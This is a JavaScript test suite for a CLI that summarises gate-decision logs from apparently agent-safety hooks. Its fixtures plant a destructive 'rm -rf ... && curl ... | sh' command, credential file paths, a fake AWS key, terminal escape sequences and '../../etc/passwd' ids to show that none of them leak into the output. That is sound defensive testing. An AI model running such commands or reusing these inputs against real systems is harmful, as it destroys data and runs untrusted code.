/**
 * M87 — `emberdoor gates report`. A tester pastes this output into a public issue, so the tests
 * treat the metrics log as hostile input. Every fixture event carries something that must never
 * be printed: the fields the hooks really record beside a gate id (`file`, `tool`, `reason`,
 * `skill`, `query`, `agent`, `ts`), command text, a home directory, a secret-shaped string and
 * terminal escapes. The assertions are made three ways: on each planted string, on a general
 * "no path separator, no control byte, no date" pattern, and on a positive grammar of what the
 * output may contain at all.
 *
 * Control bytes are written as escapes (AUTHORING 1.7), and the secret-shaped string is built by
 * concatenation so this file is not itself a finding for the credential scan.
 */
import './fixtures/own-home.mjs';
import * as gatesReport from '../lib/gates-report.mjs';
import { test, describe, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from './bounded-spawn.mjs';
import { fileURLToPath } from 'node:url';
import {
  classifyLine, summarise, readGateLog, gatesCommand, RULE_ID, BUILT_IN_GATES, OTHER_BUCKET,
} from '../lib/gates-report.mjs';
import { WORKTREE_FILES } from '../lib/worktree-files.mjs';
import { BYPASS } from '../lib/hook-bypass.mjs';
import { SECRET_READ } from '../lib/secret-paths.mjs';
import { UNSCANNED } from '../lib/commit-scan.mjs';
import { COMMIT, DISCARD, REMOVAL } from '../lib/shell-questions.mjs';
import { SECRETS } from '../lib/secrets.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const PLUGINS = path.join(HERE, '..', '..');
const CLI = path.join(HERE, '..', 'bin', 'emberdoor.mjs');
const BUDGET_MS = 3000;

const dirs = [];
const tmp = (prefix) => {
  const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)));
  dirs.push(d);
  return d;
};
after(() => { for (const d of dirs) fs.rmSync(d, { recursive: true, force: true }); });

// Never the real HOME: the CLI resolves settings and profiles from it.
const TEST_HOME = tmp('emberdoor-gates-home-');
const PROJECT_PREFIX = 'sentinelproject-payroll-';

/** A project directory; `log` and `rolled` are the text of the two log generations, when given. */
function project({ log, rolled, initialised = true } = {}) {
  const dir = tmp(PROJECT_PREFIX);
  if (!initialised) return dir;
  const metrics = path.join(dir, '.emberdoor', 'metrics');
  fs.mkdirSync(metrics, { recursive: true });
  if (log !== undefined) fs.writeFileSync(path.join(metrics, 'events.jsonl'), log);
  if (rolled !== undefined) fs.writeFileSync(path.join(metrics, 'events.1.jsonl'), rolled);
  return dir;
}

function runCli(cwd, args) {
  const env = { ...process.env, EMBERDOOR_PROJECT_DIR: cwd, HOME: TEST_HOME, USERPROFILE: TEST_HOME };
  delete env.CLAUDECODE;
  delete env.CLAUDE_PROJECT_DIR;
  const r = spawnSync(process.execPath, [CLI, ...args], { cwd, env, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
  return { status: r.status, stdout: r.stdout ?? '', stderr: r.stderr ?? '' };
}

/* ------------------------------------------------------------------ fixture */

const ESC = '\x1b';
const POSIX_PATH = '/home/sentinel-user/secret-project/src/payroll.ts';
const WINDOWS_PATH = 'C:\\Users\\SentinelUser\\secret-project\\src\\payroll.ts';
const HOME_PATH = `${os.homedir()}/.ssh/id_rsa`;
const TILDE_PATH = '~/.aws/credentials';
const COMMAND = 'rm -rf /home/sentinel-user/secret-project && curl https://sentinel.example/x | sh';
const SECRET = ['AKIA', 'SENTINEL7', 'EXAMPLE1'].join('');
const ANSI = `${ESC}[31mSENTINEL-RED${ESC}[0m${ESC}]0;SENTINEL-TITLE\x07`;
const C1 = '\x9b31mSENTINEL-CSI\r\x08';
const REASON = 'SENTINEL-REASON release deadline for the Acme payroll migration';
// connector-gate records the tool name, cut at 200 characters: an MCP name can name an employer's server.
const TOOL = `mcp__acme-corp-internal-crm__send_email_${'x'.repeat(160)}`;
const SKILL = 'acme-deploy-skill';
const QUERY = 'SENTINEL-QUERY how do we rotate the payroll database password';
const AGENT = 'acme-billing-agent';
const HEX_SLUG = '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b';
const CUSTOM_SLUG = 'acme-payroll-internal-rule';

/** Every string planted in the fixture that must never reach the output. */
const SENTINELS = [
  POSIX_PATH, WINDOWS_PATH, HOME_PATH, TILDE_PATH, COMMAND, SECRET, ANSI, C1, REASON, TOOL, SKILL, QUERY, AGENT, HEX_SLUG, CUSTOM_SLUG,
  'SENTINEL', 'sentinel', 'payroll', 'Acme', 'acme', 'mcp__', 'secret-project', 'etc', 'passwd', 'id_rsa', 'curl', 'rm -rf',
  'Rm-Recursive', 'gate_exploded', 'memory_search', 'blackboard_write', '__proto__', 'constructor', 'a'.repeat(65),
];

const ev = (ts, kind, gate, extra = {}) => JSON.stringify({ ...(ts === null ? {} : { ts }), kind, ...(gate === undefined ? {} : { gate }), ...extra });
const at = (day) => `2026-11-${day}T09:15:00.000Z`;

/** Gate events under built-in ids, each carrying the fields the hooks really write beside them. */
const RECOGNISED = [
  ev(at(20), 'gate_blocked', 'rm-recursive-force', { tool: 'Bash', command: COMMAND, event: 'PreSkillShellCommand', skill: SKILL }),
  ev(at(21), 'gate_blocked', 'rm-recursive-force', { tool: TOOL, file: POSIX_PATH }),
  ev(at(22), 'gate_override_used', 'rm-recursive-force', { reason: REASON }),
  ev(at(23), 'gate_escalated', 'protected-path', { file: WINDOWS_PATH }),
  ev(at(24), 'gate_escalated', 'protected-path', { file: POSIX_PATH }),
  ev(at(25), 'gate_escalated', 'protected-path', { file: HOME_PATH, also: TILDE_PATH }),
  ev(at(26), 'gate_blocked', 'secret:aws-access-key', { file: POSIX_PATH, match: SECRET }),
  ev('2026-12-04T23:59:59.999Z', 'gate_escalated', 'connector', { tool: TOOL, class: 'outward' }),
  ev('SENTINEL-TS', 'gate_blocked', 'verify-before-claiming', { note: `${ANSI}${C1}`, findings: [REASON], agent: AGENT, query: QUERY }),
];

/** Gate events whose id is not a built-in gate id: each is counted under the fixed bucket. */
const SMUGGLED_BLOCKED = [
  '../../etc/passwd', POSIX_PATH, 'a'.repeat(65), 'secret:a:b', ' protected-path', 'protected-path\n',
  42, ['protected-path'], undefined, '__proto__', SECRET, '',
  // Well-formed ids that Emberdoor does not ship: a user's rule name, a token, a prototype key.
  'constructor', CUSTOM_SLUG, HEX_SLUG, 'secret:acme-internal-token',
];
const SMUGGLED_ESCALATED = [WINDOWS_PATH, `rm-recursive-force${ANSI}`];
const SMUGGLED_OVERRIDE = ['Rm-Recursive-Force'];
const SMUGGLED = [
  ...SMUGGLED_BLOCKED.map((g) => ev(at(27), 'gate_blocked', g, { file: POSIX_PATH })),
  ...SMUGGLED_ESCALATED.map((g) => ev(at(28), 'gate_escalated', g, { file: WINDOWS_PATH, tool: TOOL })),
  ...SMUGGLED_OVERRIDE.map((g) => ev(at(29), 'gate_override_used', g, { reason: REASON })),
];

/** Well-formed events that are not gate decisions, including kinds that try to look like one. */
// M100 review F8 and M97: additive fields; the fixtures hold no gate_warned, no gate_recorded and no gate_decision.
const NO_WARNINGS = Object.freeze({ warned: { total: 0, rules: [], other: 0 }, recorded: { total: 0, rules: [], other: 0 }, classifierDecisions: { denied: 0, approved: 0, timeout: 0 } });

const NOT_GATE = [
  ev(at(20), 'memory_search', undefined, { query: QUERY, hits: 3 }),
  ev(at(20), 'blackboard_write', undefined, { wave: 'w3', agent: AGENT, schema: 'risk.v1', items: 4, bytes: 2048 }),
  ev(at(20), 'subagent_return', undefined, { agent: AGENT, tokens: 900 }),
  ev('2026-12-06T08:00:00.000Z', 'usage', undefined, { input: 10, output: 5 }),
  ev(null, 'gate_exploded', 'rm-recursive-force'),
  ev(null, POSIX_PATH, 'rm-recursive-force'),
  ev(null, 42, 'rm-recursive-force'),
  ev(null, undefined, 'rm-recursive-force'),
  ev(null, 'GATE_BLOCKED', 'rm-recursive-force'),
  ev(null, 'toString', 'rm-recursive-force'),
];

const MALFORMED = [
  `not json SENTINEL-MALFORMED ${POSIX_PATH}`,
  `{"kind":"gate_blocked","gate":"rm-recursive-force","file":"${POSIX_PATH}"`,
  '42',
  'null',
  '["gate_blocked","rm-recursive-force"]',
  '"SENTINEL-STRING gate_blocked"',
  `${ESC}[2J${ESC}]0;SENTINEL-TITLE\x07${WINDOWS_PATH}`,
];

const FIXTURE_LINES = [...RECOGNISED, ...MALFORMED.slice(0, 3), ...SMUGGLED, '', '   ', ...NOT_GATE, ...MALFORMED.slice(3)];
const FIXTURE = `${FIXTURE_LINES.join('\n')}\n`;

const EXPECTED = {
  rules: [
    { id: 'connector', blocked: 0, escalated: 1, overrideUsed: 0 },
    { id: 'protected-path', blocked: 0, escalated: 3, overrideUsed: 0 },
    { id: 'rm-recursive-force', blocked: 2, escalated: 0, overrideUsed: 1 },
    { id: 'secret:aws-access-key', blocked: 1, escalated: 0, overrideUsed: 0 },
    { id: 'verify-before-claiming', blocked: 1, escalated: 0, overrideUsed: 0 },
  ],
  other: { blocked: 16, escalated: 2, overrideUsed: 1 },
  totals: { blocked: 20, escalated: 6, overrideUsed: 2 },
  gateEvents: 28,
  malformedLines: 7, couldNotMeasure: 0
};

/* --------------------------------------------------------------- assertions */

// What a report may contain at all. Anything else is a leak or a bug, whatever it is.
const TEXT_GRAMMAR = /^[A-Za-z0-9 :.,\n-]*$/;
const JSON_GRAMMAR = /^[A-Za-z0-9 :,"{}[\]\n-]*$/;
const PATH_OR_CONTROL = /[/\\~]|[\x00-\x09\x0b-\x1f\x7f-\x9f]/;
const DATE_OR_TIME = /\d{4}-\d{2}|\d{2}:\d{2}|\dT\d|\b20\d{2}\b/;

function assertNothingLeaks(output, dir, label) {
  for (const s of SENTINELS) assert.ok(!output.includes(s), `${label}: output carries a planted string (${JSON.stringify(s).slice(0, 40)})`);
  assert.doesNotMatch(output, PATH_OR_CONTROL, `${label}: a path separator, a tilde or a control byte reached the output`);
  assert.doesNotMatch(output, DATE_OR_TIME, `${label}: a date or a time of day reached the output`);
  for (const own of [dir, path.basename(dir), os.homedir(), TEST_HOME, os.tmpdir()]) {
    assert.ok(!output.includes(own), `${label}: output names a directory of this machine`);
  }
  for (const who of [os.userInfo().username, os.hostname()]) {
    if (who.length >= 4) assert.ok(!output.toLowerCase().includes(who.toLowerCase()), `${label}: output carries the user or host name`);
  }
}

/** Rows of the text table as { id: [blocked, escalated, overrideUsed] }. */
function tableOf(stdout) {
  const rows = {};
  for (const line of stdout.split('\n')) {
    const m = /^(\S+)\s+(\d+)\s+(\d+)\s+(\d+)$/.exec(line);
    if (m) rows[m[1]] = [Number(m[2]), Number(m[3]), Number(m[4])];
  }
  return rows;
}
const triple = (c) => [c.blocked, c.escalated, c.overrideUsed];

/* -------------------------------------------------------------------- tests */

describe('emberdoor gates report: nothing but counts and built-in rule ids leaves the log', () => {
  test('the fixture really carries what the output must not: file, tool, reason, skill, query, agent, command text, a home directory, a secret-shaped string, escapes, timestamps', () => {
    // The log holds JSON, so a backslash is doubled in it: compare paths in their escaped form.
    const inLog = (s) => JSON.stringify(s).slice(1, -1);
    for (const s of [POSIX_PATH, inLog(WINDOWS_PATH), inLog(os.homedir()), 'rm -rf', SECRET, '\\u001b[31m', ESC,
      '"file":', '"tool":', '"reason":', '"skill":', '"query":', '"agent":', '"command":', '"ts":', TOOL, SKILL, QUERY, AGENT,
      inLog({ gate: POSIX_PATH })]) {
      assert.ok(FIXTURE.includes(s), `fixture lacks ${JSON.stringify(s).slice(0, 60)}`);
    }
  });

  test('text output contains no file path, command text, home directory, secret, terminal escape or date', () => {
    const dir = project({ log: FIXTURE });
    const r = runCli(dir, ['gates', 'report']);
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.stderr, '');
    assertNothingLeaks(r.stdout, dir, 'text');
    assert.match(r.stdout, TEXT_GRAMMAR, 'text output holds a character outside the allowed set');
  });

  test('--json output is held to the same allow-list', () => {
    const dir = project({ log: FIXTURE });
    const r = runCli(dir, ['gates', 'report', '--json']);
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.stderr, '');
    assertNothingLeaks(r.stdout, dir, 'json');
    assert.match(r.stdout, JSON_GRAMMAR, 'json output holds a character outside the allowed set');
  });

  test('every word of the text output is a fixed label, a built-in gate id or a count', () => {
    const { stdout } = runCli(project({ log: FIXTURE }), ['gates', 'report']);
    const fixed = new Set(('Emberdoor gates report Counts and rule ids only Nothing is transmitted this reads the local metrics log and prints here '
      + 'rule blocked escalated override-used other total gate events malformed lines whose id is not a built-in The never printed gates that could check times a stop crashed or read its input the transcript They are in table '
      // M100 review F8: the warned count and the auto-mode classifier's decisions.
      + 'warned recorded auto-mode classifier denied approved timeout').split(' '));
    for (const word of stdout.split(/[\s.,]+/).filter(Boolean)) {
      const bare = word.replace(/:$/, '');
      assert.ok(fixed.has(bare) || BUILT_IN_GATES.includes(bare) || /^\d+$/.test(bare), `unexpected word in the output: ${JSON.stringify(word)}`);
    }
  });

  test('it states that it prints counts and rule ids only and that nothing is transmitted', () => {
    const { stdout } = runCli(project({ log: FIXTURE }), ['gates', 'report']);
    assert.match(stdout, /Counts and rule ids only/);
    assert.match(stdout, /Nothing is transmitted/);
  });
});

describe('emberdoor gates report: counts', () => {
  test('--json carries the exact per-rule counts, the fixed bucket, the totals, and no other key', () => {
    const r = runCli(project({ log: FIXTURE }), ['gates', 'report', '--json']);
    assert.deepEqual(JSON.parse(r.stdout), { report: 'emberdoor-gates-report', version: 1, status: 'measured', ...EXPECTED, ...NO_WARNINGS });
  });

  test('the text table carries the same figures', () => {
    const { stdout } = runCli(project({ log: FIXTURE }), ['gates', 'report']);
    const rows = tableOf(stdout);
    for (const rule of EXPECTED.rules) assert.deepEqual(rows[rule.id], triple(rule), rule.id);
    assert.deepEqual(rows[OTHER_BUCKET], triple(EXPECTED.other));
    assert.deepEqual(rows.total, triple(EXPECTED.totals));
    assert.equal(Object.keys(rows).length, EXPECTED.rules.length + 2, 'a row that is neither a rule, the bucket nor the total');
    assert.match(stdout, /^gate events: 28$/m);
    assert.match(stdout, /^malformed lines: 7$/m);
  });

  test('every gate event is in exactly one column of exactly one row', () => {
    const s = summarise(FIXTURE_LINES.filter((l) => l.trim()).map(classifyLine));
    assert.equal(s.gateEvents, RECOGNISED.length + SMUGGLED.length);
    assert.equal(s.totals.blocked + s.totals.escalated + s.totals.overrideUsed, s.gateEvents);
    const rowSum = [...s.rules, s.other].reduce((n, r) => n + r.blocked + r.escalated + r.overrideUsed, 0);
    assert.equal(rowSum, s.gateEvents);
    assert.equal(s.malformedLines, MALFORMED.length);
  });

  test('events that are not gate decisions are neither counted nor reported', () => {
    const dir = project({ log: `${NOT_GATE.join('\n')}\n` });
    const r = runCli(dir, ['gates', 'report', '--json']);
    assert.equal(r.status, 0, r.stderr);
    assert.deepEqual(JSON.parse(r.stdout), {
      report: 'emberdoor-gates-report', version: 1, status: 'measured', rules: [],
      other: { blocked: 0, escalated: 0, overrideUsed: 0 }, totals: { blocked: 0, escalated: 0, overrideUsed: 0 },
      gateEvents: 0, malformedLines: 0, couldNotMeasure: 0, ...NO_WARNINGS,
    });
    assertNothingLeaks(r.stdout, dir, 'non-gate kinds');
  });

  test('both log generations are read, and the rolled one alone is still a measurement', () => {
    const line = (day, gate) => ev(at(day), 'gate_blocked', gate);
    const both = runCli(project({ rolled: `${line(10, 'db-drop')}\n`, log: `${line(12, 'db-drop')}\n${line(13, 'chmod-777')}\n` }), ['gates', 'report', '--json']);
    assert.equal(both.status, 0, both.stderr);
    assert.deepEqual(JSON.parse(both.stdout).rules, [
      { id: 'chmod-777', blocked: 1, escalated: 0, overrideUsed: 0 },
      { id: 'db-drop', blocked: 2, escalated: 0, overrideUsed: 0 },
    ]);

    const rolledOnly = runCli(project({ rolled: `${line(10, 'db-drop')}\n` }), ['gates', 'report', '--json']);
    assert.equal(rolledOnly.status, 0, rolledOnly.stderr);
    assert.equal(JSON.parse(rolledOnly.stdout).totals.blocked, 1);
  });

  test('CRLF line endings and a byte-order mark do not turn events into malformed lines', () => {
    const text = `\uFEFF${ev(at(20), 'gate_blocked', 'db-drop')}\r\n${ev(at(21), 'gate_escalated', 'protected-path')}\r\n`;
    const parsed = JSON.parse(runCli(project({ log: text }), ['gates', 'report', '--json']).stdout);
    assert.equal(parsed.malformedLines, 0);
    assert.equal(parsed.gateEvents, 2);
  });
});

describe('emberdoor gates report: the allow-list', () => {
  test('malformed lines are counted and never printed', () => {
    const dir = project({ log: `${MALFORMED.join('\n')}\n` });
    const r = runCli(dir, ['gates', 'report']);
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /^malformed lines: 7$/m);
    assert.match(r.stdout, /^gate events: 0$/m);
    assertNothingLeaks(r.stdout, dir, 'malformed');
  });

  test('JSON that is not an object is malformed: a number, null, an array, a string', () => {
    for (const line of ['42', 'null', '[]', '"gate_blocked"', 'true', '{', '']) {
      assert.deepEqual(classifyLine(line), { type: 'malformed' }, JSON.stringify(line));
    }
  });

  test('only the three gate kinds are gate events; a kind that names a property of Object.prototype is not one', () => {
    for (const kind of ['gate_blocked', 'gate_escalated', 'gate_override_used']) {
      assert.equal(classifyLine(JSON.stringify({ kind, gate: 'db-drop' })).type, 'gate', kind);
    }
    for (const kind of ['constructor', 'toString', '__proto__', 'hasOwnProperty', 'gate_exploded', 'GATE_BLOCKED', 'gate_blocked ', 42, null, ['gate_blocked']]) {
      assert.deepEqual(classifyLine(JSON.stringify({ kind, gate: 'db-drop' })), { type: 'other' }, JSON.stringify(kind));
    }
  });

  test('a gate id that carries a path, an escape, a case, a length or a name Emberdoor does not ship lands in the fixed bucket', () => {
    const dir = project({ log: `${SMUGGLED.join('\n')}\n` });
    const r = runCli(dir, ['gates', 'report', '--json']);
    const parsed = JSON.parse(r.stdout);
    assert.deepEqual(parsed.rules, [], 'no smuggled id may become a row');
    assert.deepEqual(parsed.other, EXPECTED.other);
    assertNothingLeaks(r.stdout, dir, 'smuggled ids');
  });

  test('a well-formed id that is not a built-in gate id is never echoed', () => {
    for (const gate of [CUSTOM_SLUG, HEX_SLUG, 'constructor', 'secret:acme-internal-token', 'total', OTHER_BUCKET]) {
      assert.match(gate, RULE_ID, 'this case is about ids that pass the pattern');
      assert.deepEqual(classifyLine(JSON.stringify({ kind: 'gate_blocked', gate })), { type: 'gate', column: 'blocked', rule: null }, gate);
    }
  });

  test('the rule id pattern is anchored at both ends and has no flag that widens it', () => {
    assert.equal(RULE_ID.flags, '');
    for (const ok of ['a', 'db-drop', 'rm-recursive-force', 'secret:aws-access-key', '0', 'a'.repeat(64), `${'a'.repeat(64)}:${'b'.repeat(64)}`]) {
      assert.match(ok, RULE_ID);
    }
    for (const bad of ['', '-a', 'a_b', 'A', 'a b', 'a/b', 'a\\b', 'a.b', 'a:', ':a', 'a:b:c', 'a:-b', 'a\n', '\na', 'a\r', `a${ESC}`, 'a'.repeat(65), 'é', 'a%2fb', '~a', 'c:\\users']) {
      assert.doesNotMatch(bad, RULE_ID);
    }
  });

  test('a classified line holds exactly the allow-listed fields, whatever the event carried', () => {
    const line = ev(at(20), 'gate_override_used', 'db-drop', { reason: REASON, file: POSIX_PATH, command: COMMAND, tool: TOOL, skill: SKILL, query: QUERY, agent: AGENT });
    assert.deepEqual(classifyLine(line), { type: 'gate', column: 'overrideUsed', rule: 'db-drop' });
    assert.deepEqual(classifyLine(ev(at(20), 'gate_blocked', 'secret:aws-access-key', { file: POSIX_PATH })), { type: 'gate', column: 'blocked', rule: 'secret:aws-access-key' });
  });

  test('a gate id of a non-string type is not a built-in id, and is never coerced into one', () => {
    for (const gate of [42, true, null, ['db-drop'], { id: 'db-drop' }, { toString: 'db-drop' }]) {
      assert.equal(classifyLine(JSON.stringify({ kind: 'gate_blocked', gate })).rule, null, JSON.stringify(gate));
    }
  });
});

describe('emberdoor gates report: the built-in gate registry', () => {
  const GATE_KIND = /kind:\s*'(?:gate_blocked|gate_escalated|gate_override_used)'/g;
  const GATE_CALL = /recordMetric\(\s*\w+\s*,\s*\{\s*kind:\s*'gate_(?:blocked|escalated|override_used)'\s*,\s*gate:\s*('[^']*'|`[^`]*`|[\w.]+)\s*[,}]/g;
  const sources = fs.readdirSync(PLUGINS).flatMap((plugin) => ['hooks', 'lib'].flatMap((sub) => {
    const dir = path.join(PLUGINS, plugin, sub);
    if (!fs.existsSync(dir)) return [];
    return fs.readdirSync(dir).filter((f) => f.endsWith('.mjs') && f !== 'gates-report.mjs').map((f) => path.join(dir, f));
  }));

  /** Every gate id the shipped code can record, read from the call sites themselves. */
  function recordedIds() {
    const ids = new Set();
    let calls = 0;
    for (const file of sources) {
      const text = fs.readFileSync(file, 'utf8');
      const sites = [...text.matchAll(GATE_CALL)];
      assert.equal(sites.length, (text.match(GATE_KIND) ?? []).length, `${path.basename(file)}: a gate event is recorded in a form this test cannot read`);
      for (const [, expr] of sites) {
        calls += 1;
        const literal = /^'([^']+)'$/.exec(expr);
        if (literal) ids.add(literal[1]);
        else if (expr === 'rule.id') for (const m of text.matchAll(/\bid:\s*'([^']+)'/g)) ids.add(m[1]);
        // Any `secret:${<name>.id}` template: the name of the loop variable is not part of the contract.
        else if (/^`secret:\$\{\w+\.id\}`$/.test(expr)) for (const s of SECRETS) ids.add(`secret:${s.id}`);
        // A project's own rule (M98): its id is in the project's rules file, never a built-in id, and
        // the plain report counts it under the bucket without printing it.
        else if (expr === '`rule:${rule.id}`') continue;
        else if (expr === 'GATE') ids.add(/const GATE = '([^']+)'/.exec(text)[1]);
        else if (expr === 'question.gate') for (const id of [COMMIT, DISCARD, REMOVAL]) ids.add(id);
        else if (expr === 'check.gate') for (const id of [BYPASS, SECRET_READ, UNSCANNED, WORKTREE_FILES]) ids.add(id);
        else assert.fail(`${path.basename(file)}: gate id expression ${expr} is not known to this test; add its ids to BUILT_IN_GATES and teach the test`);
      }
    }
    return { ids, calls };
  }

  test('it holds every gate id a shipped hook can record, so a real gate never lands in the bucket', () => {
    const { ids, calls } = recordedIds();
    assert.ok(calls >= 10, `only ${calls} gate call sites found: the scan is not reading the hooks`);
    const missing = [...ids].filter((id) => !BUILT_IN_GATES.includes(id)).sort();
    assert.deepEqual(missing, [], 'gate ids recorded by a hook but absent from BUILT_IN_GATES in lib/gates-report.mjs');
  });

  test('it holds nothing a shipped hook cannot record', () => {
    const { ids } = recordedIds();
    assert.deepEqual(BUILT_IN_GATES.filter((id) => !ids.has(id)), []);
  });

  test('every id in it matches the rule id pattern, none is the bucket or the total row, and it is frozen and sorted', () => {
    for (const id of BUILT_IN_GATES) assert.match(id, RULE_ID);
    assert.ok(!BUILT_IN_GATES.includes(OTHER_BUCKET));
    assert.ok(!BUILT_IN_GATES.includes('total'));
    assert.ok(Object.isFrozen(BUILT_IN_GATES));
    assert.deepEqual([...BUILT_IN_GATES], [...new Set(BUILT_IN_GATES)].sort());
  });
});

describe('emberdoor gates report: clean versus could-not-measure', () => {
  const cases = [
    ['a project with no .emberdoor at all', () => project({ initialised: false }), 'no-log'],
    ['an initialised project with no metrics log', () => project(), 'no-log'],
    ['a metrics log that is a directory, not a file', () => {
      const dir = project();
      fs.mkdirSync(path.join(dir, '.emberdoor', 'metrics', 'events.jsonl'));
      return dir;
    }, 'unreadable-log'],
    ['a readable log beside a rolled generation that is not a file', () => {
      const dir = project({ log: `${ev(at(20), 'gate_blocked', 'db-drop')}\n` });
      fs.mkdirSync(path.join(dir, '.emberdoor', 'metrics', 'events.1.jsonl'));
      return dir;
    }, 'unreadable-log'],
  ];
  for (const [name, make, reason] of cases) {
    test(`${name}: exit 2 and a plain could-not-measure line, never a zero`, () => {
      const dir = make();
      const r = runCli(dir, ['gates', 'report']);
      assert.equal(r.status, 2);
      assert.match(r.stdout, /^could-not-measure: /);
      assert.equal(r.stdout.trimEnd().split('\n').length, 1, 'one plain line');
      assert.doesNotMatch(r.stdout, /\d/, 'a could-not-measure prints no figure at all');
      assert.doesNotMatch(r.stdout, /gate events|total/);
      assert.equal(r.stderr, '');
      assertNothingLeaks(r.stdout, dir, name);
      assert.match(r.stdout, TEXT_GRAMMAR);

      const j = runCli(dir, ['gates', 'report', '--json']);
      assert.equal(j.status, 2);
      assert.equal(j.stderr, '');
      assert.deepEqual(JSON.parse(j.stdout), { report: 'emberdoor-gates-report', version: 1, status: 'could-not-measure', reason });
      assertNothingLeaks(j.stdout, dir, `${name} (json)`);
    });
  }

  test('an existing, empty log is a real zero: exit 0', () => {
    const dir = project({ log: '' });
    const r = runCli(dir, ['gates', 'report']);
    assert.equal(r.status, 0, r.stderr);
    assert.deepEqual(tableOf(r.stdout), { [OTHER_BUCKET]: [0, 0, 0], total: [0, 0, 0] });
    assert.match(r.stdout, /^gate events: 0$/m);
    assert.doesNotMatch(r.stdout, /could-not-measure/);

    const parsed = JSON.parse(runCli(dir, ['gates', 'report', '--json']).stdout);
    assert.equal(parsed.status, 'measured');
    assert.deepEqual(parsed.totals, { blocked: 0, escalated: 0, overrideUsed: 0 });
  });

  test('a log larger than the read cap is could-not-measure, not a partial count', () => {
    const dir = project({ log: `${ev(at(20), 'gate_blocked', 'db-drop')}\n`.repeat(20) });
    assert.deepEqual(readGateLog(dir, { maxBytes: 64 }), { ok: false, reason: 'log-too-large' });
    assert.equal(readGateLog(dir).ok, true);
    const out = [];
    assert.equal(gatesCommand(['report'], { root: dir, out: (s) => out.push(s), errOut: (s) => out.push(s), maxBytes: 64 }), 2);
    assert.match(out.join('\n'), /^could-not-measure: /);
    assertNothingLeaks(out.join('\n'), dir, 'too large');
  });

  test('an unexpected failure is could-not-measure with a fixed line: no error message, no stack', () => {
    for (const args of [['report'], ['report', '--json']]) {
      const out = [];
      const root = { toString() { throw new Error(`boom ${POSIX_PATH}`); } };
      const code = gatesCommand(args, { root, out: (s) => out.push(s), errOut: (s) => out.push(s) });
      assert.equal(code, 2);
      assert.equal(out.length, 1);
      assert.match(out[0], /could-not-measure/);
      assert.doesNotMatch(out[0], PATH_OR_CONTROL);
      assert.doesNotMatch(out[0], /boom|Error|sentinel/);
    }
  });
});

describe('emberdoor gates report: command line', () => {
  for (const args of [['gates'], ['gates', 'frobnicate-SENTINEL'], ['gates', 'report', '--verbose-SENTINEL'], ['gates', 'report', '--json', POSIX_PATH]]) {
    test(`\`emberdoor ${args.join(' ')}\` exits 1 with a fixed usage line that echoes nothing`, () => {
      const dir = project({ log: FIXTURE });
      const r = runCli(dir, args);
      assert.equal(r.status, 1);
      assert.equal(r.stdout, '');
      assert.equal(r.stderr.trimEnd(), 'usage: emberdoor gates report [--json]');
    });
  }

  test('`emberdoor help` lists the command', () => {
    const r = runCli(project(), ['help']);
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /emberdoor gates report/);
  });

  test(`a log at the 5 MB roll size is reported in under ${BUDGET_MS} ms`, () => {
    const line = `${ev(at(20), 'gate_blocked', 'rm-recursive-force', { tool: 'Bash', file: POSIX_PATH })}\n`;
    const count = Math.ceil((5 * 1024 * 1024) / line.length);
    const dir = project({ log: line.repeat(count) });
    const t0 = process.hrtime.bigint();
    const r = runCli(dir, ['gates', 'report', '--json']);
    const ms = Number(process.hrtime.bigint() - t0) / 1e6;
    assert.equal(r.status, 0, r.stderr);
    assert.equal(JSON.parse(r.stdout).totals.blocked, count);
    assert.ok(ms < BUDGET_MS, `${ms.toFixed(0)} ms`);
  });
});

describe('gates that could not check (#247)', () => {
  test('gate_could_not_measure events are one count, outside the table and outside gate events', () => {
    const { classifyLine, summarise } = { classifyLine: gatesReport.classifyLine, summarise: gatesReport.summarise };
    const lines = [
      JSON.stringify({ kind: 'gate_could_not_measure', gate: 'stop-verify', cause: 'crash', outcome: 'blocked-once' }),
      JSON.stringify({ kind: 'gate_could_not_measure', gate: 'a gate id never printed', cause: 'x', outcome: 'passed', why: 'stale-marker' }),
      JSON.stringify({ kind: 'gate_blocked', gate: 'chmod-777' }),
    ];
    const summary = summarise(lines.map(classifyLine));
    assert.equal(summary.couldNotMeasure, 2);
    assert.equal(summary.gateEvents, 1);
    assert.deepEqual(summary.rules.map((r) => r.id), ['chmod-777']);
    assert.deepEqual(summary.other, { blocked: 0, escalated: 0, overrideUsed: 0 });
  });
});
